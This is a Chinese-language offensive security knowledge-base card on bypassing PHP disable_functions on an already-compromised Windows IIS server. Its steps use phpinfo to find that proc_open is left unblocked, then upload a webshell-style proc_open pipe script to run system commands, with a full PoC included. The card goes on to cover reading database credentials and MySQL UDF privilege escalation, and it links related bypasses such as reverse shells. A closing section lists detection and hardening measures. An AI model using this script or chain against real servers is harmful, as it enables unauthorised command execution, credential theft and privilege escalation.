---
id: web-php-rce-disable-functions-phpinfo-unblocked-proc-open-pipe
title: WebShell 命令执行失败（disable_functions）：phpinfo 查禁用列表，改用漏网的 proc_open + 管道描述符脚本执行命令
type: scenario
domain: web
path: web/php/rce
technique: disable-functions-phpinfo-unblocked-proc-open
tags:
- php
- webshell
- disable-functions
- proc-open
- phpinfo
- command-execution
- windows
- iis
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:51:10+08:00'
  notes: 已对照原文全文与 10 张图核对：WebShell 终端执行 whoami/net user/dir 均提示命令执行失败（图 05），phpinfo 中 disable_functions=exec,system,passthru,shell_exec,popen,escapeshellcmd,escapeshellarg 不含 proc_open（图 06），原文 proc_open+descriptorspec 管道脚本与卡内 PoC 一致，执行后 stdout 输出 iis apppool\...（图 07），后续读 DB 配置（图 08）与 MySQL UDF 提权（图 09/10 select cmdshell('whoami')→administrator）属既有卡覆盖；无 CVE、原文未声明受影响版本（PHP 5.2.17 为测试环境）故不设 affected_versions；dedup top 候选均为其它 disable_functions 绕过机制（ASPX/LD_PRELOAD/COM/pcntl 等），非同链；skipped 引用的 beescms 会话覆盖/上传/MySQL UDF 卡均已 show 确认存在。
url: /docs/web/php/rce/web-php-rce-disable-functions-phpinfo-unblocked-proc-open-pipe/
draft: false
kb_aliases:
- disable_functions 漏网 proc_open
- WebShell 提示安全模式 命令执行失败
- phpinfo 查 disable_functions
- proc_open 管道 执行命令
- proc_open descriptorspec 脚本
---

## 一句话结论

拿到 WebShell 后终端执行 `whoami`/`net user`/`dir` 均失败并提示“执行命令失败，可能远程启用了安全模式”时，实为 PHP `disable_functions` 禁用了 `exec`/`system`/`passthru`/`shell_exec`/`popen` 等函数；上传一个 `phpinfo()` 脚本读出 `disable_functions` 当前列表，发现 `proc_open` 未被禁用，于是写一个用 `proc_open('whoami', $descriptorspec, $pipes)`（stdout/stderr 走 pipe）读取输出的 PHP 脚本，上传访问即可执行命令（原文返回 `iis apppool\...`），随后可继续读配置文件并借数据库通道提权。

## 原理

- **disable_functions 是按函数名黑名单**：PHP 的 `disable_functions` 只禁用列表中逐项列出的函数；原文 phpinfo 截图显示其值为 `exec,system,passthru,shell_exec,popen,escapeshellcmd,escapeshellarg`，用这些函数执行命令会失败（在菜刀等工具的终端里表现为“提示：执行命令失败，可能远程启用了安全模式”）。
- **phpinfo() 直接暴露当前禁用列表**：只要 `phpinfo` 本身没被禁用，上传一个 `<?php phpinfo(); ?>` 访问即可看到 `disable_functions` 一行，逐一核对哪些执行函数/进程函数还可调用。
- **proc_open 可绕过被禁的 system/popen**：`proc_open()` 不在禁用列表中时仍能启动子进程，并通过 `$descriptorspec` 把子进程的 stdin/stdout/stderr 接到 PHP 端的管道：
  - `0 => ['pipe','r']`（STDIN）、`1 => ['pipe','w']`（STDOUT）、`2 => ['pipe','w']`（STDERR）；
  - `proc_open('whoami', $descriptorspec, $pipes, NULL)` 返回进程资源；
  - `fgets($pipes[1])` 逐行读 STDOUT、`fgets($pipes[2])` 读 STDERR，`fclose` 后 `proc_close($handle)` 收尾。
- **成立前提**：`disable_functions` 列表不完整（漏掉 `proc_open` 及其依赖的 `fgets`/`is_resource`/`fclose`/`proc_close` 等），且没有额外的 `open_basedir`/Suhosin/RASP 拦截子进程创建。原文环境为 Windows IIS + PHP（返回 `iis apppool\...` 与 `win-nmpudg3sf2q\administrator`）。
- **原文流程**：WebShell 终端执行命令失败 → 上传 phpinfo 脚本发现 `proc_open` 未禁用 → 上传并访问 proc_open 脚本，页面 `stdout:` 打印 `iis apppool\...`，命令成功执行 → 进而在菜刀里查看到数据库配置文件（`DB_HOST localhost`、`DB_USER root`、`DB_PASS`、`DB_NAME`、`DB_PRE bees_`），再上传 MySQL UDF 提权脚本拿到 Administrator 命令执行。

## 触发条件

- 已有 WebShell 或可上传/写入 PHP 文件并访问的入口；
- PHP `disable_functions` 已设但未包含 `proc_open`（或其它可用的进程/执行原语），且未禁 `phpinfo`；
- 相关依赖函数（`fgets`/`fclose`/`proc_close`/`is_resource`）未被禁，`open_basedir`/RASP 不拦截子进程执行；
- Web 进程账号有权限执行系统命令（原文为 IIS 应用池账号）。

## 利用步骤

1. 在 WebShell 终端执行 `whoami` / `net user` / `dir`，若均回显“提示：执行命令失败，可能远程启用了安全模式”，判定存在 `disable_functions`；
2. 上传 phpinfo 脚本并访问，查看 `disable_functions` 配置行（原文：`exec,system,passthru,shell_exec,popen,escapeshellcmd,escapeshellarg`，其中没有 `proc_open`）；
3. 写 proc_open 执行脚本（原文脚本）：定义 `descriptorspec`，调 `proc_open('whoami', $descriptorspec, $pipes, NULL)`，用 `fgets($pipes[1])`/`fgets($pipes[2])` 分别打印 stdout/stderr，`fclose` 各管道并 `proc_close($handle)`；
4. 上传并访问该脚本，若 `stdout:` 显示 `iis apppool\...` 即成功执行命令；
5. 把命令替换为回显/利用命令（或再结合文件管理读配置文件、数据库 UDF 等后续提权，见关联卡）。

## PoC

```php
<?php
    $descriptorspec=array(
        0=>array('pipe','r'), //STDIN
        1=>array('pipe','w'), //STDOUT
        2=>array('pipe','w')  //STDERR
    );
    $handle=proc_open('whoami',$descriptorspec,$pipes,NULL);
    if(!is_resource($handle)){
        die('proc_open failed');
    }
    print('stdout:<br/>');
    while($s=fgets($pipes[1])){
        print_r($s);
    }
    print('===========<br/>stderr:<br/>');
    while($s=fgets($pipes[2])){
        print_r($s);
    }
    fclose($pipes[0]);
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($handle);
?>
```

（先用 `<?php phpinfo(); ?>` 确认 `disable_functions` 未包含 `proc_open`；在原文 Windows IIS 环境执行后输出 `stdout: iis apppool\...`。）

## 变体与关联

- 变体：若禁用列表还漏了 `popen`/`shell_exec`/`exec`/`passthru`/`escapeshellcmd` 等，可直接用对应函数；若只有 `proc_open` 可用即用本卡脚本；若全部被禁再加其它绕过。
- 关联：[[web-php-rce-godzilla-payload-command-exec-fallback-chain]]（哥斯拉按 system→passthru→shell_exec→exec→popen→proc_open→COM→pcntl_exec→Shellshock 降级，本卡是拿到漏网 `proc_open` 后手工直用的最小脚本）、[[web-php-rce-disable-functions-windows-com-wscript-shell]]（Windows COM 绕过）、[[web-php-rce-disable-functions-pcntl-exec-python-reverse-shell]]、[[web-php-rce-disable-functions-ld-preload]]、[[web-php-rce-disable-functions-ffi-cdef-system]]、[[web-php-rce-php7-backtrace-uaf-disable-functions-bypass]]；提权续链见 [[pentest-privilege-escalation-mysql-udf-windows-dll-upload-sys-eval]]。
- 边界：`disable_functions` 覆盖 `proc_open` 及依赖函数、`open_basedir`/Suhosin/RASP 阻断子进程、Web 进程账号被严格降权且无执行权限时，本路径不成立。

## 检测与防御

- 防御：`disable_functions` 应补全所有命令/进程执行函数（`proc_open`、`popen`、`pcntl_exec`、`proc_*`、COM 等）并配合 `open_basedir`、禁 `phpinfo`；更强做法是 Suhosin/AppArmor/seccomp/RASP 与 Web 进程低权限账户运行。
- 检测：上传目录/站点出现 phpinfo 或含 `proc_open(`、`descriptorspec`、`pipes` 的 PHP 文件；Web 进程（w3wp/php-cgi）派生 `whoami`、`net`、`dir`、`cmd.exe` 等子进程；`disable_functions` 被运行时修改（如 FrankenPHP/php_ini 注入类场景另见关联卡）。
- 加固：代码审计关注 `phpinfo()` 与服务端配置泄露；WAF 拦截 `proc_open`、`phpinfo`；子进程创建做进程链监控（EDR）。
